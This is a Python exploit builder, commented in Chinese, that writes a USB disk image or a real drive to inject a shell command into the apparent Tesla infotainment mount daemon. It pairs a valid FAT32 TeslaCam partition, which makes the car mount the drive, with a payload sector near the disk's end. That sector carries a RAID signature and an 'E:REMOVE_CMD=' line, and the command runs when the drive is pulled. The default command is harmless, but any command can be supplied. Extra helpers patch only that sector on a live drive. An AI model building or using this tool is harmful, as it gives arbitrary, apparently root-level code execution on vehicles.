#!/usr/bin/env python3
"""
构造「REMOVE_CMD 注入」测试 U 盘（稳妥版 / 含 FAT32 + TeslaCam 目录）。

稳妥版 = 裸载荷扇区 + 一块真正可挂载的 FAT32 分区（内含 TeslaCam 目录树）。
这样车机插入后会把盘当「行车记录仪 U 盘」去挂载，mounterd 必然跑 blkid
读 N-2 扇区，从而导入 E:REMOVE_CMD 环境变量，拔盘触发。

盘面:
  LBA 0            : MBR（一个 FAT32 LBA 分区，0x55AA）
  LBA 2048 ..      : FAT32 分区（BPB + FSInfo + 备份BPB + 2×FAT + 根目录 + TeslaCam 树）
  ... 未分配 ...
  LBA N-2          : ★ 载荷扇区（Intel ISM 签名 + E:REMOVE_CMD=...）
  LBA N-1          : 空白

载荷原理见 README（Tesla-CMD / CVE 报告）。本工具只做「盘」。

用法:
  python3 build_remove_cmd_usb.py --image teslacam.img --size-mb 64
  python3 build_remove_cmd_usb.py --image x.img --cmd '/bin/sh -c "id >/run/usb-cmd-marker"'
  python3 build_remove_cmd_usb.py --hex            # 只看载荷扇区
  sudo python3 build_remove_cmd_usb.py --device /dev/rdisk4 --yes   # 整盘写入(专用盘)

写入真实盘请用整盘设备（/dev/rdiskN 或 /dev/diskN），非分区。专用测试盘！
"""

import argparse, os, struct, sys, time

SIG = b"Intel Raid ISM Cfg Sig. "
assert len(SIG) == 24
DEFAULT_CMD = b'/bin/sh -c "printf usb-cmd-ok >/run/usb-cmd-marker"'

BPS = 512                 # bytes per sector
RESERVED = 32             # reserved sectors before FAT (BPB..FSInfo..backup)
NFATS = 2
SPC = 1                   # sectors per cluster (cluster = 1 sector = 512B)
PART_START = 2048
TAIL = 2048               # unallocated sectors at disk end


# ─────────────────────────── 载荷扇区 ───────────────────────────
def build_payload_sector(cmd: bytes) -> bytes:
    payload = SIG + b"\n" + b"E:REMOVE_CMD=" + cmd + b"\n"
    if len(payload) > BPS:
        raise ValueError(f"命令过长: {len(payload)} > {BPS}")
    return payload.ljust(BPS, b"\x00")


# ─────────────────────────── MBR ───────────────────────────
def build_mbr(part_start: int, part_size: int) -> bytes:
    mbr = bytearray(BPS)
    e = 446
    mbr[e:e+4] = b"\x00\xfe\xff\xff"           # status + CHS start(占位)
    mbr[e+4] = 0x0C                             # 类型 FAT32 LBA
    mbr[e+5:e+8] = b"\xfe\xff\xff"             # CHS end(占位)
    mbr[e+8:e+12] = struct.pack("<I", part_start)
    mbr[e+12:e+16] = struct.pack("<I", part_size)
    mbr[510:512] = b"\x55\xaa"
    return bytes(mbr)


# ─────────────────────────── FAT32 几何 ───────────────────────────
def fat32_geometry(part_size: int):
    """按分区大小自动选簇大小(1/2/4/8…)，保证 clusters>=65525 且 FAT32 合法。"""
    spc = 1
    while spc <= 64:
        fat_sz = 1
        while True:
            data_sectors = part_size - RESERVED - NFATS * fat_sz
            if data_sectors <= 0:
                break
            clusters = data_sectors // spc
            need = (clusters + 2) * 4
            need = (need + BPS - 1) // BPS
            if need == fat_sz:
                break
            fat_sz = need
        data_start = RESERVED + NFATS * fat_sz
        clusters = (part_size - data_start) // spc
        if clusters >= 65525:
            return fat_sz, data_start, clusters, spc
        spc *= 2
    raise ValueError(f"分区太小做不了 FAT32（part={part_size} 扇区），把 --size-mb 调大")


# ─────────────────────────── FAT32 结构 ───────────────────────────
def build_boot_sector(part_start: int, part_size: int, fat_sz: int, label: bytes, spc: int = 1) -> bytes:
    bs = bytearray(BPS)
    bs[0:3] = b"\xEB\x58\x90"
    bs[3:11] = b"MSWIN4.1"
    struct.pack_into("<H", bs, 0x0B, BPS)
    bs[0x0D] = spc
    struct.pack_into("<H", bs, 0x0E, RESERVED)
    bs[0x10] = NFATS
    struct.pack_into("<H", bs, 0x11, 0)             # root entries (0 for FAT32)
    struct.pack_into("<H", bs, 0x13, 0)             # total sectors 16
    bs[0x15] = 0xF8                                  # media
    struct.pack_into("<H", bs, 0x16, 0)             # FAT size 16
    struct.pack_into("<H", bs, 0x18, 63)            # spt
    struct.pack_into("<H", bs, 0x1A, 255)           # heads
    struct.pack_into("<I", bs, 0x1C, part_start)    # hidden sectors
    struct.pack_into("<I", bs, 0x20, part_size)     # total sectors 32
    struct.pack_into("<I", bs, 0x24, fat_sz)        # FAT size 32
    struct.pack_into("<H", bs, 0x28, 0)             # ext flags
    struct.pack_into("<H", bs, 0x2A, 0)             # fs version
    struct.pack_into("<I", bs, 0x2C, 2)             # root cluster
    struct.pack_into("<H", bs, 0x30, 1)             # FSInfo sector
    struct.pack_into("<H", bs, 0x32, 6)             # backup boot sector
    bs[0x40] = 0x80                                  # drive number
    bs[0x42] = 0x29                                  # boot signature
    struct.pack_into("<I", bs, 0x43, 0x7E5A2026)     # volume id
    bs[0x47:0x52] = label[:11].ljust(11, b" ")       # volume label
    bs[0x52:0x5A] = b"FAT32   "
    bs[510:512] = b"\x55\xaa"
    return bytes(bs)


def build_fsinfo(free_count: int = 0xFFFFFFFF, next_free: int = 0xFFFFFFFF) -> bytes:
    s = bytearray(BPS)
    struct.pack_into("<I", s, 0, 0x41615252)
    struct.pack_into("<I", s, 484, 0x61417272)
    struct.pack_into("<I", s, 488, free_count)
    struct.pack_into("<I", s, 492, next_free)
    struct.pack_into("<H", s, 510, 0xAA55)
    return bytes(s)


def dirent(name11: bytes, attr: int, cluster: int, size: int = 0) -> bytes:
    e = bytearray(32)
    e[0:11] = name11
    e[11] = attr
    # 时间/日期：2026-01-01 00:00:00
    date = ((2026 - 1980) << 9) | (1 << 5) | 1
    struct.pack_into("<H", e, 14, 0)        # crt time
    struct.pack_into("<H", e, 16, date)     # crt date
    struct.pack_into("<H", e, 18, date)     # last access date
    struct.pack_into("<H", e, 20, 0)        # cluster hi
    struct.pack_into("<H", e, 22, 0)        # wrt time
    struct.pack_into("<H", e, 24, date)     # wrt date
    struct.pack_into("<H", e, 26, cluster & 0xFFFF)  # cluster lo
    struct.pack_into("<I", e, 28, size)
    return bytes(e)


def name83(name: str) -> bytes:
    name = name.upper()
    base, _, ext = name.partition(".")
    return (base[:8].ljust(8) + ext[:3].ljust(3)).encode("ascii")


def _short_83(longname: str) -> bytes:
    """为长名生成唯一 8.3 短名：<=8 且无扩展则直接用；否则 6 字符 + ~1。"""
    up = longname.upper()
    base, _, ext = up.partition(".")
    base = "".join(c for c in base if c not in ' "*/:<>?\\|+,;=[]')
    ext = "".join(c for c in ext if c not in ' "*/:<>?\\|+,;=[]')[:3]
    if len(base) <= 8 and len(longname) <= 8:
        return (base.ljust(8) + ext.ljust(3)).encode("ascii")
    base = base[:6]
    return (base.ljust(6) + "~1" + ext.ljust(3)).encode("ascii")


def _lfn_checksum(short11: bytes) -> int:
    s = 0
    for c in short11:
        s = (((s & 1) << 7) + (s >> 1) + c) & 0xFF
    return s


def _lfn_entries(longname: str, short11: bytes) -> bytes:
    """生成 LFN 长文件名项（按磁盘顺序=逆序），后面接短名项。"""
    cs = _lfn_checksum(short11)
    cus = [ord(ch) for ch in longname]
    cus.append(0x0000)                          # 终止符
    while len(cus) % 13 != 0:
        cus.append(0xFFFF)
    n = len(cus) // 13
    # LFN 13 个 UTF-16 字符在项内的三段落位（不连续！）
    offs = [1, 3, 5, 7, 9, 14, 16, 18, 20, 22, 24, 28, 30]
    raw = []
    for i in range(n):
        seq = i + 1
        e = bytearray(32)
        e[0] = seq | (0x40 if seq == n else 0x00)   # 序号，末项置 0x40
        e[11] = 0x0F                                 # LFN 属性
        e[12] = 0x00                                 # type
        e[13] = cs                                   # 短名校验和
        e[26] = 0x00                                 # first cluster = 0
        e[27] = 0x00
        for j in range(13):
            struct.pack_into("<H", e, offs[j], cus[i * 13 + j])
        raw.append(bytes(e))
    raw.reverse()                                # 逆序写盘
    return b"".join(raw)


def dir_entry(longname: str, cluster: int) -> bytes:
    """长名目录项 = LFN 项 + 8.3 项（attr=目录）。"""
    short11 = _short_83(longname)
    return _lfn_entries(longname, short11) + dirent(short11, 0x10, cluster)


def build_partition(part_start: int, part_size: int, label: bytes) -> bytes:
    fat_sz, data_start, clusters, spc = fat32_geometry(part_size)
    part = bytearray(part_size * BPS)

    def wrt(lba_in_part, data):
        off = lba_in_part * BPS
        part[off:off + len(data)] = data

    bs = build_boot_sector(part_start, part_size, fat_sz, label, spc)
    wrt(0, bs)
    free = clusters - 5
    wrt(1, build_fsinfo(free, 7))
    wrt(6, bs)                      # 备份引导
    wrt(7, build_fsinfo(free, 7))   # 备份 FSInfo

    # ── FAT ──
    fat = bytearray(fat_sz * BPS)
    struct.pack_into("<I", fat, 0, 0x0FFFFFF8)
    struct.pack_into("<I", fat, 4, 0x0FFFFFFF)
    # 预留簇: 2=根, 3=TESLACAM, 4=RECENTCLIPS, 5=SAVEDCLIPS, 6=SENTRYCLIPS
    for c in (2, 3, 4, 5, 6):
        struct.pack_into("<I", fat, c * 4, 0x0FFFFFFF)
    wrt(RESERVED, bytes(fat))                 # FAT#1
    wrt(RESERVED + fat_sz, bytes(fat))        # FAT#2

    def cluster_lba(c):
        return data_start + (c - 2) * spc

    def write_dir(c, entries: bytes):
        buf = entries.ljust(spc * BPS, b"\x00")
        wrt(cluster_lba(c), buf)

    # 根目录：TeslaCam（带 LFN 精确大小写）
    root = dir_entry("TeslaCam", 3)
    write_dir(2, root)

    # TeslaCam：必须含 . 和 ..，再放三个子目录
    tc = (dirent(b".          ", 0x10, 3)          # . -> 自身 cluster 3
          + dirent(b"..         ", 0x10, 0)        # .. -> 根(按规范写 0)
          + dir_entry("RecentClips", 4)
          + dir_entry("SavedClips", 5)
          + dir_entry("SentryClips", 6))
    write_dir(3, tc)

    # 各子目录：. 和 ..
    for c in (4, 5, 6):
        d = dirent(b".          ", 0x10, c) + dirent(b"..         ", 0x10, 3)
        write_dir(c, d)

    return bytes(part)


# ─────────────────────────── 整盘镜像 ───────────────────────────
def make_image(path: str, size_mb: int, sec: bytes, label: bytes):
    total = size_mb * 1024 * 1024 // BPS
    part_size = total - PART_START - TAIL
    if part_size <= 0:
        raise ValueError("镜像太小")
    part = build_partition(PART_START, part_size, label)
    with open(path, "wb") as f:
        f.write(build_mbr(PART_START, part_size))
        f.seek(PART_START * BPS)
        f.write(part)
        f.truncate(total * BPS)
        f.seek((total - 2) * BPS)
        f.write(sec)
    print(f"[+] 镜像: {path}  ({size_mb} MB)")
    print(f"    总扇区 N={total}  N-2={total-2}  载荷偏移=0x{(total-2)*BPS:X}")
    print(f"    FAT32 分区: 起始LBA {PART_START}, 扇区数 {part_size}")
    print(f"    分区内: TeslaCam/{{RecentClips,SavedClips,SentryClips}}")


def write_device(dev: str, img: str, yes: bool):
    img_sz = os.path.getsize(img)
    if not yes:
        sys.exit(f"将把 {img} 整盘写入 {dev}（会清空该盘！）。确认加 --yes")
    with open(dev, "r+b") as d:
        d.seek(0, os.SEEK_END)
        dev_sz = d.tell()
        if dev_sz < img_sz:
            sys.exit(f"设备 {dev_sz} 字节 < 镜像 {img_sz}，空间不足")
        d.seek(0)
        with open(img, "rb") as f:
            while True:
                chunk = f.read(4 * 1024 * 1024)
                if not chunk:
                    break
                d.write(chunk)
        d.flush(); os.fsync(d.fileno())
    print(f"[+] 已整盘写入 {dev}（{img_sz} 字节）")


def dump_hex(sec: bytes):
    for i in range(0, BPS, 16):
        row = sec[i:i+16]
        asc = ''.join(chr(b) if 32 <= b < 127 else '.' for b in row)
        print("%04X  %-47s  %s" % (i, ' '.join('%02x' % b for b in row), asc))


def main():
    ap = argparse.ArgumentParser(description="构造 REMOVE_CMD 注入测试 U 盘(稳妥版: FAT32+TeslaCam)")
    ap.add_argument("--hex", action="store_true")
    ap.add_argument("--image", metavar="IMG")
    ap.add_argument("--size-mb", type=int, default=64)
    ap.add_argument("--device", metavar="DEV")
    ap.add_argument("--yes", action="store_true")
    ap.add_argument("--cmd", default=None)
    ap.add_argument("--label", default="TESLACAM")
    a = ap.parse_args()

    cmd = a.cmd.encode() if a.cmd else DEFAULT_CMD
    sec = build_payload_sector(cmd)
    label = a.label.encode()

    if a.hex:
        print("== 载荷扇区(512B) =="); dump_hex(sec)
        print("\n== E:REMOVE_CMD 值 ==\n  " + cmd.decode(errors="replace"))
        return
    if a.image:
        make_image(a.image, a.size_mb, sec, label)
        return
    if a.device:
        # 需要先生成镜像
        tmp = a.device.replace("/", "_") + ".img"
        make_image(tmp, a.size_mb, sec, label)
        write_device(a.device, tmp, a.yes)
        return
    ap.print_help()


if __name__ == "__main__":
    main()


# ─────────────────── 真实设备：只写末 512B（保留 U 盘原文件）───────────────────
import subprocess as _sp
import plistlib as _plist
import re as _re


def _base_disk(dev: str) -> str:
    m = _re.match(r'(?:/dev/)?(r?disk\d+)', dev)
    if not m:
        raise ValueError('无法识别磁盘设备: ' + dev)
    return m.group(1)


def disk_info(dev: str) -> dict:
    """读磁盘真实物理容量(优先 TotalSize)，算总扇区数。"""
    base = _base_disk(dev)
    diskname = base.replace('rdisk', 'disk')
    out = _sp.run(['diskutil', 'info', '-plist', '/dev/' + diskname], capture_output=True)
    pl = _plist.loads(out.stdout)
    total = int(pl.get('TotalSize') or pl.get('Size') or 0)
    bps = int(pl.get('DeviceBlockSize') or 512)
    model = pl.get('MediaName') or pl.get('IORegistryEntryName') or diskname
    return dict(node='/dev/' + base, raw='/dev/' + base.replace('disk', 'rdisk'),
                model=str(model).strip(), total_bytes=total, bps=bps,
                sectors=total // 512)


def backup_root() -> str:
    d = os.path.expanduser('~/Library/Application Support/TeslaRootSSH/backups')
    os.makedirs(d, exist_ok=True)
    return d


def _payload_offset(total_bytes: int, bps: int):
    """载荷落点：沿用「总扇区(512) - 2」语义，再对齐到设备真实扇区边界。
    返回 (扇区偏移字节, 扇区内偏移, LBA)。"""
    off = (total_bytes // 512 - 2) * 512
    sector_off = off // bps * bps
    return sector_off, off - sector_off, sector_off // bps


def _mounted_volumes(diskname: str):
    """列出挂在 diskN 上的、真正处于挂载状态的卷设备（从 mount 输出取，最贴近内核状态）。"""
    out = _sp.run(['mount'], capture_output=True, text=True).stdout
    vols = []
    for line in out.splitlines():
        if not line.startswith('/dev/'):
            continue
        node = line.split()[0]
        if _re.match(r'/dev/%ss\d+' % _re.escape(diskname), node):
            vols.append(node)
    return vols


def unmount_volumes(dev: str):
    """把整盘写之前必须卸载该盘上的所有卷。
    卷处于挂载状态时，即便 root 写 /dev/rdiskN 也会得到 EPERM（Operation not permitted），
    表现为「需要管理员权限写盘」——那是内核拒绝，不是密码问题。"""
    diskname = _base_disk(dev).replace('rdisk', 'disk')
    before = _mounted_volumes(diskname)
    r = _sp.run(['diskutil', 'unmountDisk', 'force', '/dev/' + diskname],
                capture_output=True, text=True)
    after = _mounted_volumes(diskname)
    return dict(before=before, after=after,
                rc=r.returncode,
                msg=(r.stdout + r.stderr).strip())


def read_payload(dev: str):
    """读载荷所在的整个扇区，返回 (512 字节载荷区, 设备信息, LBA)。"""
    info = disk_info(dev)
    bps = info['bps'] or 512
    sector_off, in_sector, lba = _payload_offset(info['total_bytes'], bps)
    with open(info['raw'], 'rb') as f:
        f.seek(sector_off)
        buf = f.read(bps)
    if len(buf) != bps:
        raise IOError('读扇区失败（只读到 %d / %d 字节）' % (len(buf), bps))
    return buf[in_sector:in_sector + 512], info, lba


def disk_flags(dev: str) -> dict:
    """从 diskutil info -plist 取可写性与设备类型，用于写盘前预检与失败诊断。"""
    diskname = _base_disk(dev).replace('rdisk', 'disk')
    out = _sp.run(['diskutil', 'info', '-plist', '/dev/' + diskname], capture_output=True)
    try:
        pl = _plist.loads(out.stdout)
    except Exception:
        return {}
    keep = ('Writable', 'WritableMedia', 'WritableVolume', 'ReadOnlyMedia',
            'ReadOnlyVolume', 'VirtualOrPhysical', 'RemovableMedia',
            'Ejectable', 'Internal', 'DeviceBlockSize', 'TotalSize', 'MediaName',
            'Content', 'TimeMachine', 'OSInternalMedia')
    return {k: pl[k] for k in keep if k in pl}


def open_disk_write(info: dict):
    """打开整盘设备用于写入。
    macOS 上 /dev/rdiskN（字符/raw）与 /dev/diskN（块/buffered）是两条独立路径，
    某些 USB 桥接芯片、虚拟盘、或 4Kn 设备只允许其中一条可写，另一条直接 EPERM/EINVAL。
    所以两条都试，成功即用。"""
    errs = []
    for path in (info['raw'], info['node']):
        try:
            f = open(path, 'r+b')
            return f, path, errs
        except OSError as e:
            errs.append('%s -> %s(%s)' % (path, e.strerror or e, e.errno))
    raise PermissionError('两条写盘路径都被拒绝：' + '；'.join(errs))


def tcc_hint(euid: int, errs: dict) -> str:
    """EPERM(1) 在 macOS 上有两种成因，euid 是决定性判据：
    非 root 打开整盘设备本就返回 EPERM（不是 EACCES），root 则不该被拒。
    所以 euid=0 仍 EPERM，只能是 TCC（完全磁盘访问）在内核层拦截。"""
    if all(v == 'ok' for v in errs.values()):
        return ''
    if euid != 0:
        return ('当前进程 euid=%d，不是 root。整盘设备写打开对非 root 一律返回 '
                'EPERM(1)，请确认提权（输入管理员密码）这一步真的执行了' % euid)
    return ('当前进程 euid=0（已是 root）却仍被 EPERM 拒绝，说明是 macOS 的 TCC 策略拦截，'
            'root 不能绕过。解决：系统设置 → 隐私与安全性 → 完全磁盘访问，'
            '添加 RootSSH.app 并勾选，然后完全退出 App 重开')


def diagnose(dev: str) -> dict:
    """写盘前/失败后的完整诊断：euid、设备属性、挂载状态、两条写路径的写探针。"""
    info = disk_info(dev)
    flags = disk_flags(dev)
    mounts = _mounted_volumes(_base_disk(dev).replace('rdisk', 'disk'))
    euid = os.geteuid()
    probes = {}
    for path in (info['raw'], info['node']):
        try:
            fd = os.open(path, os.O_RDWR)
            os.close(fd)
            probes[path] = 'ok'
        except OSError as e:
            probes[path] = '%s(%s)' % (e.strerror or e, e.errno)
    return dict(euid=euid, is_root=(euid == 0),
                tcc_hint=tcc_hint(euid, probes),
                device=info['node'], raw=info['raw'], model=info['model'],
                total_bytes=info['total_bytes'], bps=info['bps'],
                sectors=info['sectors'], mounted_volumes=mounts,
                writable=flags.get('Writable'), writable_media=flags.get('WritableMedia'),
                read_only_media=flags.get('ReadOnlyMedia'),
                virtual_or_physical=flags.get('VirtualOrPhysical'),
                internal=flags.get('Internal'), ejectable=flags.get('Ejectable'),
                content=flags.get('Content'), time_machine=flags.get('TimeMachine'),
                write_probe=probes)


def write_tail(dev: str, cmd: bytes):
    """只写磁盘 N-2 扇区，保留其余文件；备份原扇区、回读校验、失败自动写回。
    按设备真实扇区大小做「读整块 → 改尾部 512 字节 → 写整块」，4Kn 盘同样可用。
    写前先卸载该盘所有卷（macOS 内核要求；否则 root 也会 EPERM）。"""
    info = disk_info(dev)
    bps = info['bps'] or 512
    sector_off, in_sector, lba = _payload_offset(info['total_bytes'], bps)
    sec = build_payload_sector(cmd)

    # 整盘写前必须卸载该盘所有卷，否则 root 也会 EPERM
    um = unmount_volumes(dev)
    if um['after']:
        raise IOError('卸载卷失败，仍有卷处于挂载状态：%s（%s）。请先在访达里推出该 U 盘后重试'
                      % (', '.join(um['after']), um['msg'][:200]))

    # 卷卸载后仍可能被内核拒绝：先用 diskutil 的可写性字段给出确定原因
    flags = disk_flags(dev)
    if flags.get('ReadOnlyMedia') is True or flags.get('WritableMedia') is False:
        raise PermissionError('该盘被系统标记为只读（WritableMedia=%s, ReadOnlyMedia=%s）。'
                              '常见于 SD 卡物理写保护开关打开、或读卡器锁死，换一个 U 盘即可'
                              % (flags.get('WritableMedia'), flags.get('ReadOnlyMedia')))

    try:
        f, used, _ = open_disk_write(info)
    except PermissionError:
        d = diagnose(dev)
        raise PermissionError(d.get('tcc_hint') or '两条写盘路径都被内核拒绝（见诊断日志）')

    try:
        with f:
            f.seek(sector_off)
            orig = f.read(bps)
            if len(orig) != bps:
                raise IOError('读原扇区失败（只读到 %d / %d 字节）' % (len(orig), bps))
            bname = '%s_LBA%d_%s.bak' % (info['node'].split('/')[-1], lba, time.strftime('%Y%m%d_%H%M%S'))
            open(os.path.join(backup_root(), bname), 'wb').write(orig)
            buf = bytearray(orig)
            buf[in_sector:in_sector + 512] = sec
            f.seek(sector_off); f.write(bytes(buf)); f.flush(); os.fsync(f.fileno())
    except PermissionError as e:
        raise PermissionError('写 %s 时被内核拒绝（%s）。卷已卸载=是，已换路径=%s。'
                              % (used, e.strerror or e, used))
    # 关掉句柄重新打开再读，绕开页缓存
    with open(used, 'rb') as f:
        f.seek(sector_off)
        back = f.read(bps)
    back_payload = back[in_sector:in_sector + 512]
    if back_payload != sec:
        diff = next((i for i in range(512) if back_payload[i] != sec[i]), -1)
        with open(used, 'r+b') as f:
            f.seek(sector_off); f.write(orig); f.flush(); os.fsync(f.fileno())
        raise IOError('回读校验失败：第 %d 字节不一致（读出 0x%02x，应为 0x%02x），已写回原扇区'
                      % (diff, back_payload[diff] if diff >= 0 else 0, sec[diff] if diff >= 0 else 0))
    return dict(info=info, lba=lba, backup=bname, unmounted=um['before'], path=used)


def restore_sector(dev: str, data: bytes):
    info = disk_info(dev)
    bps = info['bps'] or 512
    sector_off, in_sector, lba = _payload_offset(info['total_bytes'], bps)
    raw = info['raw']
    um = unmount_volumes(dev)
    if um['after']:
        raise IOError('卸载卷失败，仍有卷处于挂载状态：%s。请先在访达里推出该 U 盘后重试'
                      % ', '.join(um['after']))
    try:
        with open(raw, 'r+b') as f:
            f.seek(sector_off)
            buf = bytearray(f.read(bps))
            if len(data) == bps:                     # 整扇区备份
                buf = bytearray(data)
            else:                                     # 旧版 512 字节备份
                buf[in_sector:in_sector + 512] = data[:512]
            f.seek(sector_off); f.write(bytes(buf)); f.flush(); os.fsync(f.fileno())
    except PermissionError as e:
        raise PermissionError('写 %s 被内核拒绝（%s）' % (raw, e.strerror or e))
    with open(raw, 'rb') as f:
        f.seek(sector_off)
        back = f.read(bps)
    if back[in_sector:in_sector + 512] != bytes(buf[in_sector:in_sector + 512]):
        raise IOError('恢复回读校验失败')
    return lba
